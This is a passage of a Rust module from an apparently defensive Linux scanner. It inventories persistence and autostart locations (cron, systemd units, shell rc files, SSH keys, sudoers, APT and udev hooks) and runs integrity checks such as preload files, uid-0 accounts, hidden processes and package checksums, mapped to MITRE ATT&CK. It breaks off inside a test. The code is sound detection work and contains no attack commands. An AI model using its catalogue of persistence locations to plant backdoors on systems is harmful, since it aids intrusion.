//! Deep scan: persistence mechanisms and system integrity.
//!
//! Inventories every autostart location an attacker uses to survive a reboot (cron, systemd
//! units, XDG autostart, shell rc files, `rc.local`, SSH authorized keys, sudoers) and checks
//! system integrity (dynamic linker preload file, extra uid-0 accounts, SUID binaries in
//! temporary directories, out-of-tree kernel modules, processes hidden from `/proc`).
//! Mapped to MITRE ATT&CK T1053.003, T1543.002, T1547.013, T1546.004, T1037.004, T1098.004,
//! T1548.003, T1574.006, T1136.001, T1548.001, T1547.006 and T1014.

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant, SystemTime};

use crate::security::authlog::{self, Login};
use crate::security::findings::{Category, Finding, Severity, is_temp_path, suspicious_command};
use crate::security::integrity::{self, IntegrityReport};
use crate::security::procfs;

/// Entries changed more recently than this are flagged for review
const RECENT: Duration = Duration::from_hours(7 * 24);

/// One autostart / persistence entry found on the system
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct InventoryItem {
    pub kind: &'static str,
    pub location: String,
    pub entry: String,
    /// Days since the file was last modified
    pub modified_days: Option<u64>,
}

/// Result of a deep scan
#[derive(Debug, Clone, Default)]
pub struct DeepScanReport {
    pub findings: Vec<Finding>,
    pub inventory: Vec<InventoryItem>,
    /// Locations that exist but could not be read with the current privileges
    pub unreadable: Vec<String>,
    /// Highest pid probed for hidden processes (0 if the probe was skipped)
    pub hidden_probe_max_pid: u32,
    /// Running programs checked against their installation packages
    pub integrity: IntegrityReport,
    /// Authentication logs read for SSH activity
    pub auth_logs: Vec<String>,
    /// Successful SSH logins found in the authentication logs, newest first
    pub ssh_logins: Vec<Login>,
    /// Addresses with failed SSH logins, and the number of failed attempts
    pub ssh_failed_sources: usize,
    pub ssh_failed_attempts: usize,
    pub duration_ms: u128,
}

/// Filesystem locations inspected by the deep scan (overridable for tests)
#[derive(Debug, Clone)]
pub struct ScanRoots {
    pub proc_root: PathBuf,
    pub etc: PathBuf,
    pub cron_spool: PathBuf,
    /// Home directories; derived from `etc/passwd` when empty
    pub homes: Vec<PathBuf>,
    pub temp_dirs: Vec<PathBuf>,
    pub probe_hidden_pids: bool,
    /// dpkg's per-package metadata (`*.md5sums`)
    pub dpkg_info: PathBuf,
    /// Directory holding the authentication logs
    pub log_dir: PathBuf,
    /// Spool of `at` jobs
    pub at_spool: PathBuf,
}

impl Default for ScanRoots {
    fn default() -> Self {
        Self {
            proc_root: PathBuf::from("/proc"),
            etc: PathBuf::from("/etc"),
            cron_spool: PathBuf::from("/var/spool/cron"),
            homes: Vec::new(),
            temp_dirs: ["/tmp", "/var/tmp", "/dev/shm"]
                .iter()
                .map(PathBuf::from)
                .collect(),
            probe_hidden_pids: true,
            dpkg_info: PathBuf::from("/var/lib/dpkg/info"),
            log_dir: PathBuf::from("/var/log"),
            at_spool: PathBuf::from("/var/spool/cron/atjobs"),
        }
    }
}

struct Ctx {
    now: SystemTime,
    report: DeepScanReport,
}

impl Ctx {
    fn age_days(&self, path: &Path) -> Option<u64> {
        let modified = fs::metadata(path).ok()?.modified().ok()?;
        Some(
            self.now
                .duration_since(modified)
                .unwrap_or_default()
                .as_secs()
                / 86_400,
        )
    }

    fn is_recent(&self, path: &Path) -> bool {
        fs::metadata(path)
            .and_then(|m| m.modified())
            .is_ok_and(|m| self.now.duration_since(m).unwrap_or_default() < RECENT)
    }

    /// Reads a file (invalid UTF-8 is replaced, not skipped), recording it as unreadable if it
    /// exists but cannot be read
    fn read(&mut self, path: &Path) -> Option<String> {
        match fs::read(path) {
            Ok(c) => Some(String::from_utf8_lossy(&c).into_owned()),
            Err(e) => {
                if e.kind() == std::io::ErrorKind::PermissionDenied {
                    self.report.unreadable.push(path.display().to_string());
                }
                None
            }
        }
    }

    fn list(&mut self, dir: &Path) -> Vec<PathBuf> {
        match fs::read_dir(dir) {
            Ok(entries) => {
                let mut v: Vec<PathBuf> = entries.flatten().map(|e| e.path()).collect();
                v.sort();
                v
            }
            Err(e) => {
                if e.kind() == std::io::ErrorKind::PermissionDenied {
                    self.report.unreadable.push(dir.display().to_string());
                }
                Vec::new()
            }
        }
    }

    fn inventory(&mut self, kind: &'static str, path: &Path, entry: &str) {
        let modified_days = self.age_days(path);
        self.report.inventory.push(InventoryItem {
            kind,
            location: path.display().to_string(),
            entry: entry.trim().chars().take(300).collect(),
            modified_days,
        });
    }

    fn finding(&mut self, f: Finding) {
        if !self.report.findings.iter().any(|x| x.id == f.id) {
            self.report.findings.push(f);
        }
    }

    /// Flags a suspicious line in an autostart file
    /// Flags a malicious line, or one whose executed `program` lives in a temporary directory
    fn check_line(
        &mut self,
        kind: &'static str,
        mitre: &'static str,
        path: &Path,
        line: &str,
        program: Option<&str>,
    ) {
        let path_s = path.display().to_string();
        if let Some(reason) = suspicious_command(line) {
            self.finding(Finding::new(
                format!("{kind}-cmd:{path_s}:{}", line.trim()),
                Severity::High,
                Category::Persistence,
                format!("Malicious {kind} entry: {reason}"),
                format!("{path_s}: {}", line.trim()),
                mitre,
                None,
            ));
        } else if program.is_some_and(is_temp_path) {
            self.finding(Finding::new(
                format!("{kind}-temp:{path_s}:{}", line.trim()),
                Severity::High,
                Category::Persistence,
                format!("{kind} entry runs a program from a temporary directory"),
                format!("{path_s}: {}", line.trim()),
                mitre,
                None,
            ));
        }
    }

    fn check_recent(&mut self, kind: &'static str, mitre: &'static str, path: &Path) {
        if self.is_recent(path) {
            let days = self.age_days(path).unwrap_or(0);
            self.finding(Finding::new(
                format!("{kind}-recent:{}", path.display()),
                Severity::Low,
                Category::Persistence,
                format!("Recently modified {kind} entry"),
                format!(
                    "{} was modified {days} day(s) ago — confirm you made this change",
                    path.display()
                ),
                mitre,
                None,
            ));
        }
    }
}

/// Program executed by a systemd `Exec*=` value, an XDG `Exec=` value or a shell line:
/// the first token, skipping systemd prefixes (`-@:+!`), `env` and its assignments
fn exec_program(value: &str) -> Option<&str> {
    let mut tokens = value.split_whitespace().map(|t| {
        t.trim_start_matches(['-', '@', ':', '+', '!'])
            .trim_matches(['"', '\''])
    });
    let mut first = tokens.next()?;
    if first == "env" || first.ends_with("/env") {
        first = tokens.find(|t| !t.contains('=') && !t.starts_with('-'))?;
    }
    Some(first)
}

/// Program executed by a crontab line: the first absolute path after the schedule
fn cron_program(line: &str) -> Option<&str> {
    let tokens: Vec<&str> = line.split_whitespace().collect();
    let skip = if tokens.first().is_some_and(|t| t.starts_with('@')) {
        1
    } else {
        5
    };
    tokens
        .iter()
        .skip(skip)
        .take(2)
        .copied()
        .find(|t| t.starts_with('/'))
}

fn meaningful_lines(content: &str) -> impl Iterator<Item = &str> {
    content
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
}

/// Runs the whole deep scan
pub fn deep_scan(roots: &ScanRoots) -> DeepScanReport {
    let start = Instant::now();
    let mut ctx = Ctx {
        now: SystemTime::now(),
        report: DeepScanReport::default(),
    };
    let passwd = fs::read_to_string(roots.etc.join("passwd")).unwrap_or_default();
    let homes = if roots.homes.is_empty() {
        homes_from_passwd(&passwd)
    } else {
        roots.homes.clone()
    };

    check_preload_file(&mut ctx, &roots.etc);
    check_uid0_accounts(&mut ctx, &passwd);
    check_cron(&mut ctx, &roots.etc, &roots.cron_spool);
    check_systemd(&mut ctx, &roots.etc, &homes);
    check_autostart(&mut ctx, &roots.etc, &homes);
    check_shell_rc(&mut ctx, &roots.etc, &homes);
    check_rc_local(&mut ctx, &roots.etc);
    check_ssh_keys(&mut ctx, &homes);
    check_sudoers(&mut ctx, &roots.etc);
    check_suid_in_temp(&mut ctx, &roots.temp_dirs);
    check_temp_programs(&mut ctx, &roots.temp_dirs);
    check_event_hooks(&mut ctx, &roots.etc);
    check_at_jobs(&mut ctx, &roots.at_spool);
    check_kernel(&mut ctx, &roots.proc_root);
    check_packages(&mut ctx, &roots.proc_root, &roots.dpkg_info);
    check_auth_log(&mut ctx, &roots.log_dir);
    if roots.probe_hidden_pids {
        let max = procfs::read_pid_max(&roots.proc_root);
        ctx.report.hidden_probe_max_pid = max;
        for pid in procfs::find_hidden_pids(&roots.proc_root, max) {
            ctx.finding(Finding::new(
                format!("hidden-pid:{pid}"),
                Severity::Critical,
                Category::Integrity,
                "Process hidden from the process list (rootkit)",
                format!("pid {pid} exists in /proc but is missing from its directory listing; userland rootkits hide processes this way"),
                "T1014",
                Some(pid),
            ));
        }
    }

    ctx.report
        .findings
        .sort_by(|a, b| b.severity.cmp(&a.severity).then_with(|| a.id.cmp(&b.id)));
    ctx.report.duration_ms = start.elapsed().as_millis();
    ctx.report
}

/// Home directories of root and of regular accounts
fn homes_from_passwd(passwd: &str) -> Vec<PathBuf> {
    let mut homes: Vec<PathBuf> = meaningful_lines(passwd)
        .filter_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            let uid: u32 = f.get(2)?.parse().ok()?;
            let home = PathBuf::from(f.get(5)?);
            ((uid == 0 || (1000..65534).contains(&uid)) && home.is_dir()).then_some(home)
        })
        .collect();
    homes.sort();
    homes.dedup();
    homes
}

fn check_preload_file(ctx: &mut Ctx, etc: &Path) {
    let path = etc.join("ld.so.preload");
    if let Some(content) = ctx.read(&path) {
        let libs: Vec<&str> = meaningful_lines(&content).collect();
        if !libs.is_empty() {
            ctx.inventory("ld.so.preload", &path, &libs.join(" "));
            ctx.finding(Finding::new(
                format!("ld-so-preload:{}", libs.join(",")),
                Severity::Critical,
                Category::Integrity,
                "Global library preload configured (/etc/ld.so.preload)",
                format!(
                    "{} forces {} into every dynamically linked program; rootkits (Symbiote, HiddenWasp, Azazel) use this to hide",
                    path.display(),
                    libs.join(", ")
                ),
                "T1574.006",
                None,
            ));
        }
    }
}

fn check_uid0_accounts(ctx: &mut Ctx, passwd: &str) {
    for line in meaningful_lines(passwd) {
        let f: Vec<&str> = line.split(':').collect();
        if f.get(2) == Some(&"0") && f.first().is_some_and(|n| *n != "root") {
            ctx.finding(Finding::new(
                format!("uid0:{}", f[0]),
                Severity::Critical,
                Category::Integrity,
                "Extra account with root privileges (uid 0)",
                format!("account '{}' has uid 0: it is a second root account", f[0]),
                "T1136.001",
                None,
            ));
        }
    }
}

fn check_cron(ctx: &mut Ctx, etc: &Path, spool: &Path) {
    let mut files = vec![etc.join("crontab")];
    for dir in [
        "cron.d",
        "cron.hourly",
        "cron.daily",
        "cron.weekly",
        "cron.monthly",
    ] {
        files.extend(ctx.list(&etc.join(dir)));
    }
    files.extend(ctx.list(&spool.join("crontabs")));
    files.extend(ctx.list(spool).into_iter().filter(|p| p.is_file()));
    for file in files.into_iter().filter(|p| p.is_file()) {
        let Some(content) = ctx.read(&file) else {
            continue;
        };
        let periodic_script = file
            .parent()
            .and_then(Path::file_name)
            .and_then(|n| n.to_str())
            .is_some_and(|n| n.starts_with("cron.") && n != "cron.d");
        if periodic_script {
            ctx.inventory("cron", &file, "periodic script");
        }
        for line in meaningful_lines(&content) {
            if !periodic_script {
                ctx.inventory("cron", &file, line);
            }
            ctx.check_line("cron", "T1053.003", &file, line, cron_program(line));
        }
        ctx.check_recent("cron", "T1053.003", &file);
    }
}

fn unit_files(ctx: &mut Ctx, dir: &Path, depth: u8, out: &mut Vec<PathBuf>) {
    for p in ctx.list(dir) {
        if p.is_dir() && depth > 0 {
            unit_files(ctx, &p, depth - 1, out);
        } else if p
            .extension()
            .is_some_and(|e| e == "service" || e == "timer" || e == "socket")
            && p.is_file()
        {
            out.push(p);
        }
    }
}

fn check_systemd(ctx: &mut Ctx, etc: &Path, homes: &[PathBuf]) {
    let mut units = Vec::new();
    unit_files(ctx, &etc.join("systemd/system"), 2, &mut units);
    for home in homes {
        unit_files(ctx, &home.join(".config/systemd/user"), 2, &mut units);
    }
    // a unit and its `*.wants/` symlink are the same entry: report the real file once
    let mut units: Vec<PathBuf> = units
        .into_iter()
        .map(|u| fs::canonicalize(&u).unwrap_or(u))
        .collect();
    units.sort();
    units.dedup();
    for unit in units {
        let Some(content) = ctx.read(&unit) else {
            continue;
        };
        for line in meaningful_lines(&content).filter(|l| l.starts_with("Exec")) {
            ctx.inventory("systemd", &unit, line);
            ctx.check_line(
                "systemd",
                "T1543.002",
                &unit,
                line,
                line.split_once('=').and_then(|(_, v)| exec_program(v)),
            );
        }
        ctx.check_recent("systemd", "T1543.002", &unit);
    }
}

fn check_autostart(ctx: &mut Ctx, etc: &Path, homes: &[PathBuf]) {
    let mut dirs = vec![etc.join("xdg/autostart")];
    dirs.extend(homes.iter().map(|h| h.join(".config/autostart")));
    for dir in dirs {
        for file in ctx.list(&dir) {
            let Some(content) = ctx.read(&file) else {
                continue;
            };
            for line in meaningful_lines(&content).filter(|l| l.starts_with("Exec=")) {
                ctx.inventory("autostart", &file, line);
                ctx.check_line(
                    "autostart",
                    "T1547.013",
                    &file,
                    line,
                    line.split_once('=').and_then(|(_, v)| exec_program(v)),
                );
            }
            ctx.check_recent("autostart", "T1547.013", &file);
        }
    }
}

fn check_shell_rc(ctx: &mut Ctx, etc: &Path, homes: &[PathBuf]) {
    let mut files = vec![
        etc.join("profile"),
        etc.join("bash.bashrc"),
        etc.join("zsh/zshrc"),
    ];
    files.extend(
        ctx.list(&etc.join("profile.d"))
            .into_iter()
            .filter(|p| p.extension().is_some_and(|e| e == "sh")),
    );
    for home in homes {
        for rc in [
            ".bashrc",
            ".bash_profile",
            ".bash_login",
            ".profile",
            ".zshrc",
            ".zprofile",
            ".zshenv",
        ] {
            files.push(home.join(rc));
        }
    }
    for file in files.into_iter().filter(|p| p.is_file()) {
        let Some(content) = ctx.read(&file) else {
            continue;
        };
        for line in meaningful_lines(&content) {
            if suspicious_command(line).is_some() {
                ctx.inventory("shell-rc", &file, line);
            }
            ctx.check_line("shell-rc", "T1546.004", &file, line, None);
        }
    }
}

fn check_rc_local(ctx: &mut Ctx, etc: &Path) {
    let path = etc.join("rc.local");
    let Some(content) = ctx.read(&path) else {
        return;
    };
    let lines: Vec<&str> = meaningful_lines(&content)
        .filter(|l| *l != "exit 0")
        .collect();
    let executable = fs::metadata(&path).is_ok_and(|m| m.permissions().mode() & 0o111 != 0);
    if executable && !lines.is_empty() {
        for line in &lines {
            ctx.inventory("rc.local", &path, line);
            ctx.check_line("rc.local", "T1037.004", &path, line, exec_program(line));
        }
        ctx.finding(Finding::new(
            format!("rc-local:{}", lines.join(";")),
            Severity::Medium,
            Category::Persistence,
            "Commands run at boot from /etc/rc.local",
            format!(
                "{} is executable and runs {} command(s) as root at boot",
                path.display(),
                lines.len()
            ),
            "T1037.004",
            None,
        ));
    }
}

fn check_ssh_keys(ctx: &mut Ctx, homes: &[PathBuf]) {
    for home in homes {
        for name in ["authorized_keys", "authorized_keys2"] {
            let path = home.join(".ssh").join(name);
            if !path.exists() {
                continue;
            }
            let Some(content) = ctx.read(&path) else {
                continue;
            };
            let keys: Vec<&str> = meaningful_lines(&content).collect();
            for key in &keys {
                let comment = key.split_whitespace().last().unwrap_or("");
                let forced = if key.contains("command=") {
                    " (forced command)"
                } else {
                    ""
                };
                ctx.inventory("ssh-key", &path, &format!("{comment}{forced}"));
            }
            if ctx.is_recent(&path) && !keys.is_empty() {
                ctx.finding(Finding::new(
                    format!("ssh-key-recent:{}", path.display()),
                    Severity::Medium,
                    Category::Persistence,
                    "SSH authorized_keys changed recently",
                    format!(
                        "{} ({} key(s)) was modified {} day(s) ago; attackers add keys for password-less access that survives password resets",
                        path.display(),
                        keys.len(),
                        ctx.age_days(&path).unwrap_or(0)
                    ),
                    "T1098.004",
                    None,
                ));
            }
        }
    }
}

fn check_sudoers(ctx: &mut Ctx, etc: &Path) {
    let mut files = vec![etc.join("sudoers")];
    files.extend(ctx.list(&etc.join("sudoers.d")));
    for file in files.into_iter().filter(|p| p.is_file()) {
        let Some(content) = ctx.read(&file) else {
            continue;
        };
        for line in meaningful_lines(&content).filter(|l| l.contains("NOPASSWD")) {
            ctx.inventory("sudoers", &file, line);
            let compact: String = line.split_whitespace().collect();
            if compact.contains("NOPASSWD:ALL") {
                ctx.finding(Finding::new(
                    format!("sudo-nopasswd:{}:{line}", file.display()),
                    Severity::Medium,
                    Category::Persistence,
                    "Password-less sudo for every command",
                    format!("{}: {line}", file.display()),
                    "T1548.003",
                    None,
                ));
            }
        }
        ctx.check_recent("sudoers", "T1548.003", &file);
    }
}

fn check_suid_in_temp(ctx: &mut Ctx, temp_dirs: &[PathBuf]) {
    fn walk(ctx: &mut Ctx, dir: &Path, depth: u8) {
        for p in ctx.list(dir) {
            let Ok(meta) = fs::symlink_metadata(&p) else {
                continue;
            };
            if meta.is_dir() && depth > 0 {
                walk(ctx, &p, depth - 1);
            } else if meta.is_file() && meta.permissions().mode() & 0o6000 != 0 {
                ctx.finding(Finding::new(
                    format!("suid-temp:{}", p.display()),
                    Severity::High,
                    Category::Integrity,
                    "SUID/SGID binary in a temporary directory",
                    format!(
                        "{} (mode {:o}) runs with its owner's privileges; privilege-escalation backdoors are planted like this",
                        p.display(),
                        meta.permissions().mode() & 0o7777
                    ),
                    "T1548.001",
                    None,
                ));
            }
        }
    }
    for dir in temp_dirs {
        walk(ctx, dir, 3);
    }
}

/// Executable programs (ELF files with an execute bit) stored in temporary directories:
/// downloaded payloads are written there before they run (MITRE ATT&CK T1105)
fn check_temp_programs(ctx: &mut Ctx, temp_dirs: &[PathBuf]) {
    /// Upper bound on the entries looked at, so a huge /tmp cannot stall the scan
    const MAX_ENTRIES: usize = 20_000;
    fn walk(ctx: &mut Ctx, dir: &Path, depth: u8, budget: &mut usize) {
        for p in ctx.list(dir) {
            if *budget == 0 {
                return;
            }
            *budget -= 1;
            let Ok(meta) = fs::symlink_metadata(&p) else {
                continue;
            };
            let name = p.file_name().map_or_default(|n| n.to_string_lossy());
            if meta.is_dir() {
                // AppImage mounts hold the image's own programs
                if depth > 0 && !name.starts_with(".mount_") {
                    walk(ctx, &p, depth - 1, budget);
                }
                continue;
            }
            if !meta.is_file() || meta.permissions().mode() & 0o111 == 0 || name.contains(".so") {
                continue;
            }
            let mut magic = [0_u8; 4];
            let is_elf = fs::File::open(&p)
                .and_then(|mut f| std::io::Read::read_exact(&mut f, &mut magic))
                .is_ok()
                && magic == *b"\x7fELF";
            if is_elf {
                ctx.inventory("temp-program", &p, "executable ELF program");
                let shm = p.starts_with("/dev/shm") || p.starts_with("/run/shm");
                ctx.finding(Finding::new(
                    format!("temp-elf:{}", p.display()),
                    if shm { Severity::High } else { Severity::Medium },
                    Category::Integrity,
                    "Executable program stored in a temporary directory",
                    format!(
                        "{} ({} bytes, modified {} day(s) ago) is a compiled program in a temporary directory, where downloaded payloads are typically dropped{}",
                        p.display(),
                        meta.len(),
                        ctx.age_days(&p).unwrap_or(0),
                        if shm { "; /dev/shm is memory-only and a favourite hiding place" } else { "" }
                    ),
                    "T1105",
                    None,
                ));
            }
        }
    }
    let mut budget = MAX_ENTRIES;
    for dir in temp_dirs {
        walk(ctx, dir, 3, &mut budget);
    }
}

/// Programs run automatically on system events: udev device rules (`RUN+=`), login banner
/// scripts (`update-motd.d`), package manager hooks (APT `*-Invoke`), network change scripts
/// (`NetworkManager` dispatcher) and `SysV` init scripts. Attackers hide persistence in all of them
/// (Elastic Security Labs, "Linux Detection Engineering — persistence mechanisms").
fn check_event_hooks(ctx: &mut Ctx, etc: &Path) {
    // udev rules
    for file in ctx.list(&etc.join("udev/rules.d")) {
        let Some(content) = ctx.read(&file) else {
            continue;
        };
        for line in
            meaningful_lines(&content).filter(|l| l.contains("RUN") || l.contains("PROGRAM"))
        {
            ctx.inventory("udev", &file, line);
            let program = ["RUN+=\"", "RUN=\"", "PROGRAM=\""]
                .iter()
                .find_map(|m| line.split_once(m).map(|(_, v)| v))
                .and_then(|v| v.split('"').next())
                .and_then(exec_program);
            ctx.check_line("udev", "T1546", &file, line, program);
        }
        ctx.check_recent("udev", "T1546", &file);
    }
    // scripts run as root at every login (message of the day), and by NetworkManager on
    // every network change
    for (dir, kind, mitre) in [
        ("update-motd.d", "motd", "T1037"),
        ("NetworkManager/dispatcher.d", "nm-dispatcher", "T1546"),
    ] {
        for file in ctx.list(&etc.join(dir)).into_iter().filter(|p| p.is_file()) {
            ctx.inventory(kind, &file, "script");
            if let Some(content) = ctx.read(&file) {
                for line in meaningful_lines(&content) {
                    ctx.check_line(kind, mitre, &file, line, exec_program(line));
                }
            }
            ctx.check_recent(kind, mitre, &file);
        }
    }
    // APT hooks: commands run by apt / dpkg on every update or install. Only the strings
    // inside an `…Invoke { "cmd"; };` block are commands (other blocks hold package patterns)
    for file in ctx.list(&etc.join("apt/apt.conf.d")) {
        let Some(content) = ctx.read(&file) else {
            continue;
        };
        for line in apt_invoke_lines(&content) {
            ctx.inventory("apt-hook", &file, line);
            for command in line.split('"').skip(1).step_by(2) {
                ctx.check_line("apt-hook", "T1546", &file, command, exec_program(command));
            }
        }
        ctx.check_recent("apt-hook", "T1546", &file);
    }
    // SysV init scripts
    for file in ctx
        .list(&etc.join("init.d"))
        .into_iter()
        .filter(|p| p.is_file())
    {
        ctx.inventory("init.d", &file, "init script");
        ctx.check_recent("init.d", "T1037.004", &file);
    }
}

/// Lines of an APT configuration file that belong to a `Pre-Invoke` / `Post-Invoke` block
fn apt_invoke_lines(content: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut in_block = false;
    for line in meaningful_lines(content).filter(|l| !l.starts_with("//")) {
        if line.contains("Invoke") {
            out.push(line);
            in_block = line.contains('{') && !line.contains('}');
        } else if in_block {
            out.push(line);
            in_block = !line.contains('}');
        }
    }
    out
}

/// Jobs scheduled once with `at` (MITRE ATT&CK T1053.002)
fn check_at_jobs(ctx: &mut Ctx, spool: &Path) {
    for file in ctx.list(spool).into_iter().filter(|p| p.is_file()) {
        let Some(content) = ctx.read(&file) else {
            continue;
        };
        // the job script ends with the user's command after environment setup
        let command = meaningful_lines(&content)
            .filter(|l| !l.contains('=') && !l.starts_with("cd ") && !l.starts_with("umask"))
            .last()
            .unwrap_or("")
            .to_string();
        ctx.inventory("at", &file, &command);
        ctx.check_line("at", "T1053.002", &file, &command, exec_program(&command));
    }
}

/// Running programs compared with the checksums of the packages that installed them
fn check_packages(ctx: &mut Ctx, proc_root: &Path, dpkg_info: &Path) {
    use std::os::unix::fs::MetadataExt;
    // processes in another mount namespace report paths inside their own filesystem view:
    // containers, snaps and flatpaks run files the host's package database does not describe,
    // while sandboxed systemd services (private namespace, same /usr) run the host's files.
    // Keep a process when it shares our namespace or runs the very file at that host path.
    let own_ns = fs::read_link(proc_root.join("self/ns/mnt")).ok();
    let same_file = |a: &Path, b: &Path| match (fs::metadata(a), fs::metadata(b)) {
        (Ok(x), Ok(y)) => x.dev() == y.dev() && x.ino() == y.ino(),
        _ => false,
    };
    let exes: Vec<(String, PathBuf)> = procfs::list_pids(proc_root)
        .into_iter()
        .filter_map(|pid| {
            let dir = proc_root.join(pid.to_string());
            let exe = dir.join("exe");
            let path = fs::read_link(&exe).ok()?;
            if path.to_string_lossy().ends_with(" (deleted)") {
                return None;
            }
            let shared_ns = own_ns.is_some() && fs::read_link(dir.join("ns/mnt")).ok() == own_ns;
            (shared_ns || same_file(&exe, &path))
                .then(|| (path.to_string_lossy().into_owned(), exe))
        })
        .collect();
    let report = integrity::verify_executables(dpkg_info, exes);
    for (path, package) in &report.modified {
        ctx.finding(Finding::new(
            format!("pkg-modified:{path}"),
            Severity::Critical,
            Category::Integrity,
            "Running system program differs from its installed package",
            format!(
                "{path} does not match the checksum recorded when package '{package}' was installed: trojaned builds of sshd, ps, ls, netstat... replace the originals like this. Reinstall it (sudo apt install --reinstall {package}) and investigate how it changed"
            ),
            "T1554",
            None,
        ));
    }
    for path in &report.unowned {
        ctx.finding(Finding::new(
            format!("pkg-unowned:{path}"),
            Severity::Low,
            Category::Integrity,
            "Running program in a system directory that no package installed",
            format!(
                "{path} runs from a system directory but does not belong to any installed package — fine if you installed it by hand"
            ),
            "T1036.005",
            None,
        ));
    }
    ctx.report.integrity = report;
}

/// Failed and successful SSH logins from the authentication log
fn check_auth_log(ctx: &mut Ctx, log_dir: &Path) {
    /// Failed attempts from one address before it counts as password guessing
    const BRUTE_FORCE_ATTEMPTS: usize = 10;
    for name in ["auth.log", "secure"] {
        let path = log_dir.join(name);
        if path.exists() && fs::File::open(&path).is_err() {
            ctx.report.unreadable.push(path.display().to_string());
        }
    }
    let auth = authlog::read(log_dir);
    let mut sources: Vec<(&String, &authlog::FailedSource)> = auth
        .failures
        .iter()
        .filter(|(_, f)| f.attempts >= BRUTE_FORCE_ATTEMPTS)
        .collect();
    sources.sort_by(|a, b| b.1.attempts.cmp(&a.1.attempts).then_with(|| a.0.cmp(b.0)));
    if !sources.is_empty() {
        let top: Vec<String> = sources
            .iter()
            .take(5)
            .map(|(ip, f)| {
                let users: Vec<&str> = f.users.iter().take(4).map(String::as_str).collect();
                format!(
                    "{ip} ({} attempts, users {}, last {})",
                    f.attempts,
                    users.join("/"),
                    f.last_time
                )
            })
            .collect();
        ctx.finding(Finding::new(
            "ssh-bruteforce",
            Severity::Medium,
            Category::Network,
            "SSH password guessing (brute force)",
            format!(
                "{} address(es) failed {BRUTE_FORCE_ATTEMPTS}+ SSH logins: {}{} — disable password logins or use fail2ban",
                sources.len(),
                top.join("; "),
                if sources.len() > 5 { "; …" } else { "" }
            ),
            "T1110.001",
            None,
        ));
    }
    for login in &auth.logins {
        let failed_before = auth.failures.get(&login.from).map_or(0, |f| f.attempts);
        ctx.inventory(
            "ssh-login",
            Path::new(auth.files.last().map_or("auth.log", String::as_str)),
            &format!(
                "{} {} from {} ({})",
                login.time, login.user, login.from, login.method
            ),
        );
        if failed_before >= 5 {
            ctx.finding(Finding::new(
                format!("ssh-login-after-guessing:{}:{}", login.from, login.user),
                Severity::High,
                Category::Network,
                "SSH login succeeded from an address that was guessing passwords",
                format!(
                    "{} logged in as {} at {} ({}) after {failed_before} failed attempts from the same address — change the password and check what the session did",
                    login.from, login.user, login.time, login.method
                ),
                "T1110.001",
                None,
            ));
        } else if login.user == "root" && login.method == "password" {
            ctx.finding(Finding::new(
                format!("ssh-root-password:{}", login.from),
                Severity::Medium,
                Category::Network,
                "Root logged in over SSH with a password",
                format!(
                    "root logged in from {} at {} with a password; root password logins are the main brute-force target",
                    login.from, login.time
                ),
                "T1078.003",
                None,
            ));
        }
    }
    ctx.report.ssh_failed_sources = auth.failures.len();
    ctx.report.ssh_failed_attempts = auth.failures.values().map(|f| f.attempts).sum();
    ctx.report.ssh_logins = auth.logins.into_iter().rev().take(100).collect();
    ctx.report.auth_logs = auth.files;
}

/// Out-of-tree (O) or unsigned (E) modules, from `/proc/modules`
fn parse_tainted_modules(modules: &str) -> Vec<String> {
    modules
        .lines()
        .filter_map(|l| {
            let name = l.split_whitespace().next()?;
            let flags = l.rsplit_once('(')?.1.split(')').next()?;
            (flags.contains('O') || flags.contains('E')).then(|| format!("{name} ({flags})"))
        })
        .collect()
}

fn check_kernel(ctx: &mut Ctx, proc_root: &Path) {
    let Some(modules) = ctx.read(&proc_root.join("modules")) else {
        return;
    };
    let tainted = parse_tainted_modules(&modules);
    let path = proc_root.join("modules");
    for m in &tainted {
        ctx.inventory("kernel-module", &path, m);
    }
    if !tainted.is_empty() {
        // the module list is part of the id: dismissing today's drivers does not hide a module
        // loaded later
        let names: Vec<&str> = tainted
            .iter()
            .filter_map(|m| m.split_whitespace().next())
            .collect();
        ctx.finding(Finding::new(
            format!("kernel-modules-oot:{}", names.join(",")),
            Severity::Low,
            Category::Integrity,
            "Out-of-tree or unsigned kernel modules loaded",
            format!(
                "{} — expected for proprietary drivers (e.g. NVIDIA, VirtualBox); anything else may be a kernel rootkit",
                tainted.join(", ")
            ),
            "T1547.006",
            None,
        ));
    }
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::similar_names,
    clippy::too_many_lines,
    clippy::assert_is_empty
)]
mod tests {
    use super::*;
    use std::fmt::Write;
    use std::sync::atomic::{AtomicU32, Ordering};

    static N: AtomicU32 = AtomicU32::new(0);

    /// A throwaway fake root under the system temp dir
    struct Fake(PathBuf);
    impl Fake {
        fn new() -> Self {
            let dir = std::env::temp_dir().join(format!(
                "vensniffer-deepscan-{}-{}",
                std::process::id(),
                N.fetch_add(1, Ordering::Relaxed)
            ));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(&dir).unwrap();
            Self(dir)
        }
        fn write(&self, rel: &str, content: &str) -> PathBuf {
            let p = self.0.join(rel);
            fs::create_dir_all(p.parent().unwrap()).unwrap();
            fs::write(&p, content).unwrap();
            p
        }
        fn roots(&self) -> ScanRoots {
            ScanRoots {
                proc_root: self.0.join("proc"),
                etc: self.0.join("etc"),
                cron_spool: self.0.join("spool"),
                homes: vec![self.0.join("home/u")],
                temp_dirs: vec![self.0.join("tmp")],
                probe_hidden_pids: false,
                dpkg_info: self.0.join("dpkg-info"),
                log_dir: self.0.join("log"),
                at_spool: self.0.join("atjobs"),
            }
        }
    }
    impl Drop for Fake {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    fn ids(r: &DeepScanReport) -> Vec<String> {
        r.findings.iter().map(|f| f.id.clone()).collect()
    }

    #[test]
    fn test_clean_fake_system() {
        let f = Fake::new();
        f.write(
            "etc/passwd",
            "root:x:0:0:root:/root:/bin/bash\nu:x:1000:1000::/home/u:/bin/bash\n",
        );
        f.write(
            "etc/crontab",
            "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
        );
        f.write(
            "etc/systemd/system/multi-user.target.wants/foo.service",
            "[Service]\nExecStart=/usr/bin/foo --daemon\n",
        );
        f.write(
            "home/u/.bashrc",
            "alias ll='ls -l'\nexport PATH=$HOME/bin:$PATH\n",
